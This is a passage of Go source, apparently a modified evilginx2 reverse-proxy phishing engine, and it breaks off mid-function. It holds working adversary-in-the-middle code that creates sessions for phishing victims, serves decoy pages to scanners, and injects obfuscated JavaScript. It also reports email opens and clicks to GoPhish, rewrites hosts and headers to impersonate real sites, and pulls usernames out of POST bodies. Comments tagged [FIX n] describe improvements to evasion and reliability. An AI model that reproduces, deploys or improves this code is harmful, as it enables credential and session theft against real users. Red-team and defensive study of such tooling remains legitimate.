/*

This source file is a modified version of what was taken from the amazing bettercap (https://github.com/bettercap/bettercap) project.
Credits go to Simone Margaritelli (@evilsocket) for providing awesome piece of code!

*/

package core

import (
	"bufio"
	"bytes"
	"crypto/rand"
	"crypto/rc4"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"html"
	"io"
	"io/ioutil"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/net/proxy"

	"github.com/elazarl/goproxy"
	"github.com/fatih/color"
	"github.com/go-acme/lego/v3/challenge/tlsalpn01"
	"github.com/inconshreveable/go-vhost"
	http_dialer "github.com/mwitkow/go-http-dialer"

	"github.com/kgretzky/evilginx2/database"
	"github.com/kgretzky/evilginx2/log"
)

const (
	CONVERT_TO_ORIGINAL_URLS = 0
	CONVERT_TO_PHISHING_URLS = 1
)

const (
	httpReadTimeout  = 45 * time.Second
	httpWriteTimeout = 45 * time.Second

	// [FIX 5] IP whitelist pruning interval
	pruneInterval = 10 * time.Minute
	// [FIX 7] ipMaxAge is the lifetime of a whitelist entry. Must match the
	// TTL used by whitelistIP. Previously whitelistIP hardcoded 10m while
	// pruneIPs used a 30m cutoff, so expired entries lingered for an extra
	// 20-30m. Now both use this single constant and prune removes anything
	// whose stored expiry is in the past.
	ipMaxAge = 10 * time.Minute
)

// original borrowed from Modlishka project (https://github.com/drk1wi/Modlishka)
var MATCH_URL_REGEXP = regexp.MustCompile(`\b(http[s]?:\/\/|\\\\|http[s]:\\x2F\\x2F)(([A-Za-z0-9-]{1,63}\.)?[A-Za-z0-9]+(-[a-z0-9]+)*\.)+(arpa|root|aero|biz|cat|com|coop|edu|gov|info|int|jobs|mil|mobi|museum|name|net|org|pro|tel|travel|bot|inc|game|xyz|cloud|live|today|online|shop|tech|art|site|wiki|ink|vip|lol|club|click|ac|ad|ae|af|ag|ai|al|am|an|ao|aq|ar|as|at|au|aw|ax|az|ba|bb|bd|be|bf|bg|bh|bi|bj|bm|bn|bo|br|bs|bt|bv|bw|by|bz|ca|cc|cd|cf|cg|ch|ci|ck|cl|cm|cn|co|cr|cu|cv|cx|cy|cz|dev|de|dj|dk|dm|do|dz|ec|ee|eg|er|es|et|eu|fi|fj|fk|fm|fo|fr|ga|gb|gd|ge|gf|gg|gh|gi|gl|gm|gn|gp|gq|gr|gs|gt|gu|gw|gy|hk|hm|hn|hr|ht|hu|id|ie|il|im|in|io|iq|ir|is|it|je|jm|jo|jp|ke|kg|kh|ki|km|kn|kr|kw|ky|kz|la|lb|lc|li|lk|lr|ls|lt|lu|lv|ly|ma|mc|md|mg|mh|mk|ml|mm|mn|mo|mp|mq|mr|ms|mt|mu|mv|mw|mx|my|mz|na|nc|ne|nf|ng|ni|nl|no|np|nr|nu|nz|om|pa|pe|pf|pg|ph|pk|pl|pm|pn|pr|ps|pt|pw|py|qa|re|ro|ru|rw|sa|sb|sc|sd|se|sg|sh|si|sj|sk|sl|sm|sn|so|sr|st|su|sv|sy|sz|tc|td|tf|tg|th|tj|tk|tl|tm|tn|to|tp|tr|tt|tv|tw|tz|ua|ug|uk|um|us|uy|uz|va|vc|ve|vg|vi|vn|vu|wf|ws|ye|yt|yu|za|zm|zw)|([0-9]{1,3}\.{3}[0-9]{1,3})\b`)
var MATCH_URL_REGEXP_WITHOUT_SCHEME = regexp.MustCompile(`\b(([A-Za-z0-9-]{1,63}\.)?[A-Za-z0-9]+(-[a-z0-9]+)*\.)+(arpa|root|aero|biz|cat|com|coop|edu|gov|info|int|jobs|mil|mobi|museum|name|net|org|pro|tel|travel|bot|inc|game|xyz|cloud|live|today|online|shop|tech|art|site|wiki|ink|vip|lol|club|click|ac|ad|ae|af|ag|ai|al|am|an|ao|aq|ar|as|at|au|aw|ax|az|ba|bb|bd|be|bf|bg|bh|bi|bj|bm|bn|bo|br|bs|bt|bv|bw|by|bz|ca|cc|cd|cf|cg|ch|ci|ck|cl|cm|cn|co|cr|cu|cv|cx|cy|cz|dev|de|dj|dk|dm|do|dz|ec|ee|eg|er|es|et|eu|fi|fj|fk|fm|fo|fr|ga|gb|gd|ge|gf|gg|gh|gi|gl|gm|gn|gp|gq|gr|gs|gt|gu|gw|gy|hk|hm|hn|hr|ht|hu|id|ie|il|im|in|io|iq|ir|is|it|je|jm|jo|jp|ke|kg|kh|ki|km|kn|kr|kw|ky|kz|la|lb|lc|li|lk|lr|ls|lt|lu|lv|ly|ma|mc|md|mg|mh|mk|ml|mm|mn|mo|mp|mq|mr|ms|mt|mu|mv|mw|mx|my|mz|na|nc|ne|nf|ng|ni|nl|no|np|nr|nu|nz|om|pa|pe|pf|pg|ph|pk|pl|pm|pn|pr|ps|pt|pw|py|qa|re|ro|ru|rw|sa|sb|sc|sd|se|sg|sh|si|sj|sk|sl|sm|sn|so|sr|st|su|sv|sy|sz|tc|td|tf|tg|th|tj|tk|tl|tm|tn|to|tp|tr|tt|tv|tw|tz|ua|ug|uk|um|us|uy|uz|va|vc|ve|vg|vi|vn|vu|wf|ws|ye|yt|yu|za|zm|zw)|([0-9]{1,3}\.{3}[0-9]{1,3})\b`)

// defaultTrustedProxyCIDRs is the set of upstream proxies whose forwarding
// headers (CF-Connecting-IP, X-Forwarded-For, ...) we are willing to trust.
// Defaults to Cloudflare's published edge ranges. Operators behind a different
// reverse proxy can override via EVILGINX_TRUSTED_PROXIES (comma-separated
// CIDRs). When the immediate TCP peer is NOT in this set, the headers are
// ignored and the peer address itself is used — this closes the spoofing hole
// where any client could send CF-Connecting-IP and bypass the blacklist.
var defaultTrustedProxyCIDRs = []string{
	"173.245.48.0/20", "103.21.244.0/22", "103.22.200.0/22", "103.31.4.0/22",
	"141.101.64.0/18", "108.162.192.0/18", "190.93.240.0/20", "188.114.96.0/20",
	"197.234.240.0/22", "198.41.128.0/17", "162.158.0.0/15", "104.16.0.0/13",
	"104.24.0.0/14", "172.64.0.0/13", "131.0.72.0/22",
	"2400:cb00::/32", "2606:4700::/32", "2803:f800::/32", "2405:b500::/32",
	"2405:8100::/32", "2a06:98c0::/29", "2c0f:f248::/32",
}

func parseTrustedProxyCIDRs(list []string) []*net.IPNet {
	var out []*net.IPNet
	for _, s := range list {
		s = strings.TrimSpace(s)
		if s == "" {
			continue
		}
		if _, n, err := net.ParseCIDR(s); err == nil {
			out = append(out, n)
		}
	}
	return out
}

// [FIX 6] Per-request regexes were being compiled inside the DoFunc bodies.
// Hoisted to package scope so each request pays zero compile cost.
var (
	redirRe     = regexp.MustCompile(`^\/s\/([^\/]*)`)
	jsInjectRe  = regexp.MustCompile(`^\/s\/([^\/]*)\/([^\/]*)`)
	jsonCtypeRe = regexp.MustCompile(`application\/\w*\+?json`)
	formCtypeRe = regexp.MustCompile(`application\/x-www-form-urlencoded`)
	jsNonceRe   = regexp.MustCompile(`(?i)<script.*nonce=['"]([^'"]*)`)
	bodyCloseRe = regexp.MustCompile(`(?i)(<\s*/\s*body\s*>)`)
	headOpenRe  = regexp.MustCompile(`(?i)(<\s*head\s*>)`)
)

// [FIX 1] parseClientIP handles IPv4, IPv6, host:port, [ipv6]:port, and
// comma-separated X-Forwarded-For tails. The previous SplitN(":", 2)[0]
// produced garbage ("[2001", "2001") for IPv6 clients, so blacklist checks
// and session.RemoteAddr were both wrong.
func parseClientIP(s string) string {
	s = strings.TrimSpace(s)
	if s == "" {
		return ""
	}
	if host, _, err := net.SplitHostPort(s); err == nil {
		return host
	}
	if ip := net.ParseIP(s); ip != nil {
		return s
	}
	// Fallback: strip a trailing :digits suffix (host:port without brackets,
	// or malformed input from an intermediate proxy).
	if idx := strings.LastIndex(s, ":"); idx >= 0 {
		if _, err := strconv.Atoi(s[idx+1:]); err == nil {
			return s[:idx]
		}
	}
	return s
}

type HttpProxy struct {
	Server            *http.Server
	Proxy             *goproxy.ProxyHttpServer
	crt_db            *CertDb
	cfg               *Config
	db                *database.Database
	bl                *Blacklist
	gophish           *GoPhish
	sniListener       net.Listener
	isRunning         int32 // atomic [FIX 8]
	sessions          map[string]*Session
	sids              map[string]int
	cookieName        string
	last_sid          int
	developer         bool
	ip_whitelist      map[string]int64
	ip_sids           map[string]string
	auto_filter_mimes []string
	ip_mtx            sync.Mutex
	// [FIX 4] session_mtx was declared Mutex but never used; now RWMutex
	// guarding sessions, sids, and last_sid. Per-Session fields are guarded
	// by Session.mu (see session.go).
	session_mtx sync.RWMutex
	fp_mtx      sync.Mutex
	fp_rt       http.RoundTripper
	fp_rt_fp    string
	// trustedProxies is the parsed defaultTrustedProxyCIDRs (or the
	// EVILGINX_TRUSTED_PROXIES override). Consulted by isTrustedPeer. [FIX 1]
	trustedProxies []*net.IPNet
	rw_mtx         sync.Mutex
	rw_tokens      map[string]rwTokenEntry
	bg_mtx         sync.Mutex
	bg_ip_paths    map[string]map[string]int64
	dc_mtx         sync.Mutex
	dc_cache       map[string]decoyCacheEntry

	// [FIX 5] pruner lifecycle
	stopCh chan struct{}
}

type ProxySession struct {
	SessionId    string
	Created      bool
	PhishDomain  string
	PhishletName string
	Index        int
}

// [FIX 4] session map helpers — all reads/writes of p.sessions, p.sids, and
// p.last_sid go through these so concurrent handlers cannot race.
func (p *HttpProxy) getSession(sid string) (*Session, bool) {
	if sid == "" {
		return nil, false
	}
	p.session_mtx.RLock()
	defer p.session_mtx.RUnlock()
	s, ok := p.sessions[sid]
	return s, ok
}

func (p *HttpProxy) getSessionIndex(sid string) (int, bool) {
	if sid == "" {
		return 0, false
	}
	p.session_mtx.RLock()
	defer p.session_mtx.RUnlock()
	idx, ok := p.sids[sid]
	return idx, ok
}

func (p *HttpProxy) addSession(sid string, s *Session) int {
	p.session_mtx.Lock()
	defer p.session_mtx.Unlock()
	idx := p.last_sid
	p.last_sid += 1
	p.sessions[sid] = s
	p.sids[sid] = idx
	return idx
}

// isTrustedPeer reports whether the immediate TCP peer is in the configured
// trusted-proxy CIDR set. Only when this is true do we trust forwarding
// headers like CF-Connecting-IP or X-Forwarded-For. [FIX 1]
func (p *HttpProxy) isTrustedPeer(remoteAddr string) bool {
	host, _, err := net.SplitHostPort(remoteAddr)
	if err != nil {
		host = remoteAddr
	}
	ip := net.ParseIP(host)
	if ip == nil {
		return false
	}
	for _, n := range p.trustedProxies {
		if n.Contains(ip) {
			return true
		}
	}
	return false
}

// set the value of the specified key in the JSON body
func SetJSONVariable(body []byte, key string, value interface{}, as_bool bool) ([]byte, error) {
	var data map[string]interface{}
	if err := json.Unmarshal(body, &data); err != nil {
		return nil, err
	}
	if as_bool {
		if s, ok := value.(string); ok {
			if b, e := strconv.ParseBool(strings.ToLower(s)); e == nil {
				data[key] = b
			} else {
				data[key] = value
			}
		} else {
			data[key] = value
		}
	} else {
		data[key] = value
	}
	newBody, err := json.Marshal(data)
	if err != nil {
		return nil, err
	}
	return newBody, nil
}

func NewHttpProxy(hostname string, port int, cfg *Config, crt_db *CertDb, db *database.Database, bl *Blacklist, developer bool) (*HttpProxy, error) {
	p := &HttpProxy{
		Proxy:             goproxy.NewProxyHttpServer(),
		Server:            nil,
		crt_db:            crt_db,
		cfg:               cfg,
		db:                db,
		bl:                bl,
		gophish:           NewGoPhish(),
		isRunning:         0,
		last_sid:          0,
		developer:         developer,
		ip_whitelist:      make(map[string]int64),
		ip_sids:           make(map[string]string),
		auto_filter_mimes: []string{"text/html", "application/json", "application/javascript", "text/javascript", "application/x-javascript"},
		rw_tokens:         make(map[string]rwTokenEntry),
		bg_ip_paths:       make(map[string]map[string]int64),
		dc_cache:          make(map[string]decoyCacheEntry),
		stopCh:            make(chan struct{}),
	}

	// [FIX 1] load the trusted-proxy CIDR list. Default is Cloudflare; the
	// EVILGINX_TRUSTED_PROXIES env var can override for other reverse proxies.
	trusted := defaultTrustedProxyCIDRs
	if env := os.Getenv("EVILGINX_TRUSTED_PROXIES"); env != "" {
		trusted = strings.Split(env, ",")
	}
	p.trustedProxies = parseTrustedProxyCIDRs(trusted)

	p.Server = &http.Server{
		Addr:         fmt.Sprintf("%s:%d", hostname, port),
		Handler:      p.Proxy,
		ReadTimeout:  httpReadTimeout,
		WriteTimeout: httpWriteTimeout,
	}

	if cfg.proxyConfig.Enabled {
		err := p.setProxy(cfg.proxyConfig.Enabled, cfg.proxyConfig.Type, cfg.proxyConfig.Address, cfg.proxyConfig.Port, cfg.proxyConfig.Username, cfg.proxyConfig.Password)
		if err != nil {
			log.Error("proxy: %v", err)
			cfg.EnableProxy(false)
		} else {
			log.Info("enabled proxy: " + cfg.proxyConfig.Address + ":" + strconv.Itoa(cfg.proxyConfig.Port))
		}
	}

	p.cookieName = strings.ToLower(GenRandomString(8))
	p.sessions = make(map[string]*Session)
	p.sids = make(map[string]int)

	p.Proxy.Verbose = false

	// validate upstream TLS fingerprint configuration at startup
	if err := p.applyFingerprint(); err != nil {
		log.Error("fingerprint: %v", err)
	}

	p.Proxy.NonproxyHandler = http.HandlerFunc(func(w http.ResponseWriter, req *http.Request) {
		req.URL.Scheme = "https"
		req.URL.Host = req.Host
		p.Proxy.ServeHTTP(w, req)
	})

	p.Proxy.OnRequest().HandleConnect(goproxy.AlwaysMitm)

	p.Proxy.OnRequest().
		DoFunc(func(req *http.Request, ctx *goproxy.ProxyCtx) (*http.Request, *http.Response) {
			ps := &ProxySession{
				SessionId:    "",
				Created:      false,
				PhishDomain:  "",
				PhishletName: "",
				Index:        -1,
			}
			ctx.UserData = ps
			hiblue := color.New(color.FgHiBlue)

			// upstream uTLS fingerprint + HTTP/2, installed per-request because
			// goproxy prefers ctx.RoundTripper over ctx.Proxy.Tr.
			// getFingerprintRT takes no args — it reads the proxy dialer from
			// p.Proxy.Tr.Dial internally and folds it into the cache key. The
			// earlier fpDial field / arg approach was wrong for this design.
			if rt, err := p.getFingerprintRT(); err != nil {
				log.Debug("fingerprint: %v", err)
			} else if rt != nil {
				ctx.RoundTripper = goproxy.RoundTripperFunc(func(r *http.Request, c *goproxy.ProxyCtx) (*http.Response, error) {
					return rt.RoundTrip(r)
				})
			}

			// [FIX 1] IPv6-safe client IP extraction.
			from_ip := parseClientIP(req.RemoteAddr)

			// Resolve the real client IP behind a proxy chain.
			// CF-Connecting-IP is Cloudflare's canonical single-IP header;
			// X-Forwarded-For is a comma-separated list "<client>, <edge>, ..."
			// so we take the first (leftmost) entry and only THEN parse out the
			// host (IPv4 or IPv6) with the IPv6-safe parser.
			//
			// [FIX 1] Only trust these headers when the immediate TCP peer is a
			// known trusted proxy. Otherwise any client could forge
			// CF-Connecting-IP and bypass the blacklist / poison session
			// attribution.
			if p.isTrustedPeer(req.RemoteAddr) {
				proxyHeaders := []string{"CF-Connecting-IP", "X-Forwarded-For", "X-Real-IP", "X-Client-IP", "True-Client-IP", "Client-IP"}
				for _, h := range proxyHeaders {
					origin_ip := req.Header.Get(h)
					if origin_ip != "" {
						if idx := strings.Index(origin_ip, ","); idx >= 0 {
							origin_ip = origin_ip[:idx]
						}
						from_ip = parseClientIP(origin_ip)
						break
					}
				}
			}

			if p.cfg.GetBlacklistMode() != "off" {
				if p.bl.IsBlacklisted(from_ip) {
					if p.bl.IsVerbose() {
						log.Warning("blacklist: request from ip address '%s' was blocked", from_ip)
					}
					return p.blockRequest(req)
				}
				if p.cfg.GetBlacklistMode() == "all" {
					// [FIX 2] whitelisted IPs must NOT be blocked in "all" mode.
					// Previously the return was unconditional, so "all" blocked
					// everyone including whitelisted clients.
					if !p.bl.IsWhitelisted(from_ip) {
						err := p.bl.AddIP(from_ip)
						if p.bl.IsVerbose() {
							if err != nil {
								log.Error("blacklist: %s", err)
							} else {
								log.Warning("blacklisted ip address: %s", from_ip)
							}
						}
						return p.blockRequest(req)
					}
				}
			}

			// Tier 2: resolve rewritten URL token (/r/<token>)
			if strings.HasPrefix(req.URL.Path, "/r/") {
				if orig, ok := p.resolveRewriteToken(req.URL.Path[3:]); ok {
					if u, err := url.Parse(orig); err == nil {
						// [FIX 12] The token stores only path+query (see
						// storeRewriteToken in tier2.go) — NOT the host. So
						// u.Host here is "" and assigning it to req.URL.Host
						// clears whatever URL.Host was set. The host is instead
						// carried by req.Host (phish host) and swapped to the
						// original host by replaceHostWithOriginal later in the
						// request path. Do NOT assign URL.Host from u.Host.
						req.URL.Path = u.Path
						req.URL.RawQuery = u.RawQuery
					}
				}
			}

			req_url := req.URL.Scheme + "://" + req.Host + req.URL.Path
			o_host := req.Host
			lure_url := req_url
			req_path := req.URL.Path
			if req.URL.RawQuery != "" {
				req_url += "?" + req.URL.RawQuery
			}

			pl := p.getPhishletByPhishHost(req.Host)
			remote_addr := from_ip

			// Tier 2: passive botguard - flagged requests get served the decoy site
			if p.botguardCheck(req, remote_addr, pl) {
				return p.serveDecoy(req)
			}

			// [FIX 6] hoisted regexes
			if jsInjectRe.MatchString(req.URL.Path) {
				ra := jsInjectRe.FindStringSubmatch(req.URL.Path)
				if len(ra) >= 3 {
					session_id := ra[1]
					js_id := ra[2]
					if strings.HasSuffix(js_id, ".js") {
						js_id = js_id[:len(js_id)-3]
						if s, ok := p.getSession(session_id); ok {
							if pl == nil {
								log.Warning("js_inject: phishlet not found for host: '%s'", req.Host)
								return req, goproxy.NewResponse(req, "application/javascript", 200, "")
							}
							var d_body string
							js_params := &s.Params

							script, err := pl.GetScriptInjectById(js_id, js_params)
							if err == nil {
								d_body += obfuscateJS(script, p.cfg.GetObfuscationJS()) + "\n\n"
							} else {
								log.Warning("js_inject: script not found: '%s'", js_id)
							}
							resp := goproxy.NewResponse(req, "application/javascript", 200, string(d_body))
							return req, resp
						} else {
							log.Warning("js_inject: session not found: '%s'", session_id)
						}
					}
				}
			} else if redirRe.MatchString(req.URL.Path) {
				ra := redirRe.FindStringSubmatch(req.URL.Path)
				if len(ra) >= 2 {
					session_id := ra[1]
					if strings.HasSuffix(session_id, ".js") {
						session_id = session_id[:len(session_id)-3]
						if s, ok := p.getSession(session_id); ok {
							var d_body string
							if !s.IsFinished() {
								if rurl := s.GetRedirectURL(); rurl != "" {
									dynamic_redirect_js := DYNAMIC_REDIRECT_JS
									dynamic_redirect_js = strings.ReplaceAll(dynamic_redirect_js, "{session_id}", s.Id)
									d_body += dynamic_redirect_js + "\n\n"
								}
							}
							resp := goproxy.NewResponse(req, "application/javascript", 200, string(d_body))
							return req, resp
						} else {
							log.Warning("js: session not found: '%s'", session_id)
						}
					} else {
						if _, ok := p.getSession(session_id); ok {
							redirect_url, ok := p.waitForRedirectUrl(session_id)
							if ok {
								type ResponseRedirectUrl struct {
									RedirectUrl string `json:"redirect_url"`
								}
								d_json, err := json.Marshal(&ResponseRedirectUrl{RedirectUrl: redirect_url})
								if err == nil {
									s_index, _ := p.getSessionIndex(session_id)
									log.Important("[%d] dynamic redirect to URL: %s", s_index, redirect_url)
									resp := goproxy.NewResponse(req, "application/json", 200, string(d_json))
									return req, resp
								}
							}
							resp := goproxy.NewResponse(req, "application/json", 408, "")
							return req, resp
						} else {
							log.Warning("api: session not found: '%s'", session_id)
						}
					}
				}
			}

			phishDomain, phished := p.getPhishDomain(req.Host)
			if phished {
				pl_name := ""
				if pl != nil {
					pl_name = pl.Name
					ps.PhishletName = pl_name
				}
				session_cookie := getSessionCookieName(pl_name, p.cookieName)

				ps.PhishDomain = phishDomain
				req_ok := false
				if p.handleSession(req.Host) && pl != nil {
					l, err := p.cfg.GetLureByPath(pl_name, o_host, req_path)
					if err == nil {
						log.Debug("triggered lure for path '%s'", req_path)
					}

					var create_session bool = true
					var ok bool = false
					sc, err := req.Cookie(session_cookie)
					if err == nil {
						ps.Index, ok = p.getSessionIndex(sc.Value)
						if ok {
							create_session = false
							ps.SessionId = sc.Value
							p.whitelistIP(remote_addr, ps.SessionId, pl.Name)
						} else {
							log.Error("[%s] wrong session token: %s (%s) [%s]", hiblue.Sprint(pl_name), req_url, req.Header.Get("User-Agent"), remote_addr)
						}
					} else {
						if l == nil && p.isWhitelistedIP(remote_addr, pl.Name) {
							create_session = false
							req_ok = true
						}
					}

					if create_session {
						if !p.cfg.IsSiteHidden(pl_name) {
							if l != nil {
								if l.PausedUntil > 0 && time.Unix(l.PausedUntil, 0).After(time.Now()) {
									log.Warning("[%s] lure is paused: %s [%s]", hiblue.Sprint(pl_name), req_url, remote_addr)
									return p.blockRequest(req)
								}

								if len(l.UserAgentFilter) > 0 {
									re, err := regexp.Compile(l.UserAgentFilter)
									if err == nil {
										if !re.MatchString(req.UserAgent()) {
											log.Warning("[%s] unauthorized request (user-agent rejected): %s (%s) [%s]", hiblue.Sprint(pl_name), req_url, req.Header.Get("User-Agent"), remote_addr)

											if p.cfg.GetBlacklistMode() == "unauth" {
												if !p.bl.IsWhitelisted(from_ip) {
													err := p.bl.AddIP(from_ip)
													if p.bl.IsVerbose() {
														if err != nil {
															log.Error("blacklist: %s", err)
														} else {
															log.Warning("blacklisted ip address: %s", from_ip)
														}
													}
												}
											}
											return p.blockRequest(req)
										}
									} else {
										log.Error("lures: user-agent filter regexp is invalid: %v", err)
									}
								}

								session, err := NewSession(pl.Name)
								if err == nil {
									p.extractParams(session, req.URL)

									if p.cfg.GetGoPhishAdminUrl() != "" && p.cfg.GetGoPhishApiKey() != "" {
										if trackParam, ok := session.Params["o"]; ok {
											if trackParam == "track" {
												rid, ok := session.Params["rid"]
												if ok && rid != "" {
													log.Info("[gophish] [%s] email opened: %s (%s)", hiblue.Sprint(pl_name), req.Header.Get("User-Agent"), remote_addr)
													p.gophish.Setup(p.cfg.GetGoPhishAdminUrl(), p.cfg.GetGoPhishApiKey(), p.cfg.GetGoPhishInsecureTLS())
													err = p.gophish.ReportEmailOpened(rid, remote_addr, req.Header.Get("User-Agent"))
													if err != nil {
														log.Error("gophish: %s", err)
													}
													return p.trackerImage(req)
												}
											}
										}
									}

									// [FIX 4] atomic session index allocation + map insert
									sid := p.addSession(session.Id, session)
									log.Important("[%d] [%s] new visitor has arrived: %s (%s)", sid, hiblue.Sprint(pl_name), req.Header.Get("User-Agent"), remote_addr)
									log.Info("[%d] [%s] landing URL: %s", sid, hiblue.Sprint(pl_name), req_url)

									if p.cfg.GetGoPhishAdminUrl() != "" && p.cfg.GetGoPhishApiKey() != "" {
										rid, ok := session.Params["rid"]
										if ok && rid != "" {
											p.gophish.Setup(p.cfg.GetGoPhishAdminUrl(), p.cfg.GetGoPhishApiKey(), p.cfg.GetGoPhishInsecureTLS())
											err = p.gophish.ReportEmailLinkClicked(rid, remote_addr, req.Header.Get("User-Agent"))
											if err != nil {
												log.Error("gophish: %s", err)
											}
										}
									}

									landing_url := req_url
									if err := p.db.CreateSession(session.Id, pl.Name, landing_url, req.Header.Get("User-Agent"), remote_addr); err != nil {
										log.Error("database: %v", err)
									}

									session.RemoteAddr = remote_addr
									session.UserAgent = req.Header.Get("User-Agent")
									session.SetRedirectURL(pl.RedirectUrl)
									if l.RedirectUrl != "" {
										session.SetRedirectURL(l.RedirectUrl)
									}
									if rurl := session.GetRedirectURL(); rurl != "" {
										if phished, ok := p.replaceUrlWithPhished(rurl); ok {
											session.SetRedirectURL(phished)
										}
									}
									session.SetPhishLure(l)
									log.Debug("redirect URL (lure): %s", session.GetRedirectURL())

									ps.SessionId = session.Id
									ps.Created = true
									ps.Index = sid
									p.whitelistIP(remote_addr, ps.SessionId, pl.Name)

									req_ok = true
								}
							} else {
								log.Warning("[%s] unauthorized request: %s (%s) [%s]", hiblue.Sprint(pl_name), req_url, req.Header.Get("User-Agent"), remote_addr)

								if p.cfg.GetBlacklistMode() == "unauth" {
									if !p.bl.IsWhitelisted(from_ip) {
										err := p.bl.AddIP(from_ip)
										if p.bl.IsVerbose() {
											if err != nil {
												log.Error("blacklist: %s", err)
											} else {
												log.Warning("blacklisted ip address: %s", from_ip)
											}
										}
									}
								}
								return p.blockRequest(req)
							}
						} else {
							log.Warning("[%s] request to hidden phishlet: %s (%s) [%s]", hiblue.Sprint(pl_name), req_url, req.Header.Get("User-Agent"), remote_addr)
						}
					}
				}

				if ps.SessionId == "" && p.handleSession(req.Host) {
					if !req_ok {
						return p.blockRequest(req)
					}
				}

				if ps.SessionId != "" {
					if s, ok := p.getSession(ps.SessionId); ok {
						l, err := p.cfg.GetLureByPath(pl_name, o_host, req_path)
						if err == nil {
							if l.Redirector != "" {
								if !p.isForwarderUrl(req.URL) {
									if s.GetRedirectorName() == "" {
										s.SetRedirectorName(l.Redirector)
										s.SetLureDirPath(req_path)
									}

									t_dir := l.Redirector
									if !filepath.IsAbs(t_dir) {
										redirectors_dir := p.cfg.GetRedirectorsDir()
										t_dir = filepath.Join(redirectors_dir, t_dir)
									}

									index_path1 := filepath.Join(t_dir, "index.html")
									index_path2 := filepath.Join(t_dir, "index.htm")
									index_found := ""
									if _, err := os.Stat(index_path1); !os.IsNotExist(err) {
										index_found = index_path1
									} else if _, err := os.Stat(index_path2); !os.IsNotExist(err) {
										index_found = index_path2
									}

									if _, err := os.Stat(index_found); !os.IsNotExist(err) {
										html, err := ioutil.ReadFile(index_found)
										if err == nil {

											html = p.injectOgHeaders(l, html)

											body := string(html)
											body = p.replaceHtmlParams(body, lure_url, &s.Params)

											resp := goproxy.NewResponse(req, "text/html", http.StatusOK, body)
											if resp != nil {
												return req, resp
											} else {
												log.Error("lure: failed to create html redirector response")
											}
										} else {
											log.Error("lure: failed to read redirector file: %s", err)
										}

									} else {
										log.Error("lure: redirector file does not exist: %s", index_found)
									}
								}
							}
						} else if s.GetRedirectorName() != "" {
							rel_parts := []string{}
							req_path_parts := strings.Split(req_path, "/")
							lure_path_parts := strings.Split(s.GetLureDirPath(), "/")

							for n, dname := range req_path_parts {
								if len(dname) > 0 {
									path_add := true
									if n < len(lure_path_parts) {
										if req_path_parts[n] == lure_path_parts[n] {
											path_add = false
										}
									}
									if path_add {
										rel_parts = append(rel_parts, req_path_parts[n])
									}
								}

							}
							rel_path := filepath.Join(rel_parts...)

							t_dir := s.GetRedirectorName()
							if !filepath.IsAbs(t_dir) {
								redirectors_dir := p.cfg.GetRedirectorsDir()
								t_dir = filepath.Join(redirectors_dir, t_dir)
							}

							path := filepath.Join(t_dir, rel_path)

							abs, err1 := filepath.Abs(path)
							base, err2 := filepath.Abs(t_dir)
							if err1 != nil || err2 != nil ||
								(abs != base && !strings.HasPrefix(abs, base+string(os.PathSeparator))) {
								log.Warning("lure: redirector path escapes redirectors dir, refusing: %s", req_path)
								return p.blockRequest(req)
							}

							if _, err := os.Stat(path); !os.IsNotExist(err) {
								fdata, err := ioutil.ReadFile(path)
								if err == nil {
									mime_type := getContentType(req_path, fdata)
									resp := goproxy.NewResponse(req, mime_type, http.StatusOK, "")
									if resp != nil {
										resp.Body = io.NopCloser(bytes.NewReader(fdata))
										return req, resp
									} else {
										log.Error("lure: failed to create redirector data file response")
									}
								} else {
									log.Error("lure: failed to read redirector data file: %s", err)
								}
							}
						}
					}
				}

				if pl != nil {
					_, err := p.cfg.GetLureByPath(pl_name, o_host, req_path)
					if err == nil {
						rurl := pl.GetLoginUrl()
						u, err := url.Parse(rurl)
						if err == nil {
							if strings.ToLower(req_path) != strings.ToLower(u.Path) {
								resp := goproxy.NewResponse(req, "text/html", http.StatusFound, "")
								if resp != nil {
									resp.Header.Add("Location", rurl)
									return req, resp
								}
							}
						}
					}
				}

				if p.cfg.IsLureHostnameValid(req.Host) {
					log.Debug("lure hostname detected - returning 404 for request: %s", req_url)

					resp := goproxy.NewResponse(req, "text/html", http.StatusNotFound, "")
					if resp != nil {
						return req, resp
					}
				}

				if r_host, ok := p.replaceHostWithOriginal(req.Host); ok {
					req.Host = r_host
					// [FIX 12] URL.Host must track the Host header when we
					// swap it — relying on a downstream layer to fill it in
					// from req.Host is fragile. Set both at the same point.
					req.URL.Host = r_host
				}

				origin := req.Header.Get("Origin")
				if origin != "" {
					if o_url, err := url.Parse(origin); err == nil {
						if r_host, ok := p.replaceHostWithOriginal(o_url.Host); ok {
							o_url.Host = r_host
							req.Header.Set("Origin", o_url.String())
						}
					}
				}

				req.Header.Set("Cache-Control", "no-cache")

				sec_fetch_dest := req.Header.Get("Sec-Fetch-Dest")
				if sec_fetch_dest != "" {
					if sec_fetch_dest == "iframe" {
						req.Header.Set("Sec-Fetch-Dest", "document")
					}
				}

				referer := req.Header.Get("Referer")
				if referer != "" {
					if o_url, err := url.Parse(referer); err == nil {
						if r_host, ok := p.replaceHostWithOriginal(o_url.Host); ok {
							o_url.Host = r_host
							req.Header.Set("Referer", o_url.String())
						}
					}
				}

				if pl != nil {
					qs := req.URL.Query()
					if len(qs) > 0 {
						for gp := range qs {
							for i, v := range qs[gp] {
								qs[gp][i] = string(p.patchUrls(pl, []byte(v), CONVERT_TO_ORIGINAL_URLS))
							}
						}
						req.URL.RawQuery = qs.Encode()
					}
				}

				if pl != nil && ps.SessionId != "" {
					body, err := ioutil.ReadAll(req.Body)
					if err == nil {
						req.Body = ioutil.NopCloser(bytes.NewBuffer([]byte(body)))

						body = p.patchUrls(pl, body, CONVERT_TO_ORIGINAL_URLS)
						req.ContentLength = int64(len(body))

						log.Debug("POST: %s", req.URL.Path)
						// [FIX 14] full-body debug log is a credential leak if
						// debug is left on in a live run; gate it behind an
						// explicit env var so operators opt in deliberately.
						if os.Getenv("EVILGINX_LOG_BODY") == "1" {
							log.Debug("POST body = %s", body)
						}

						contentType := req.Header.Get("Content-type")

						// [FIX 6] hoisted regexes
						if jsonCtypeRe.MatchString(contentType) {

							if pl.username.tp == "json" {
								um := pl.username.search.FindStringSubmatch(string(body))
								if um != nil && len(um) > 1 {
									p.setSessionUsername(ps.SessionId, um[1])
									log.Success("[%d] Username: [%s]", ps.Index, um[1])
									if err := p.db.SetSessionUsername(ps.SessionId, um[1]); err != nil {
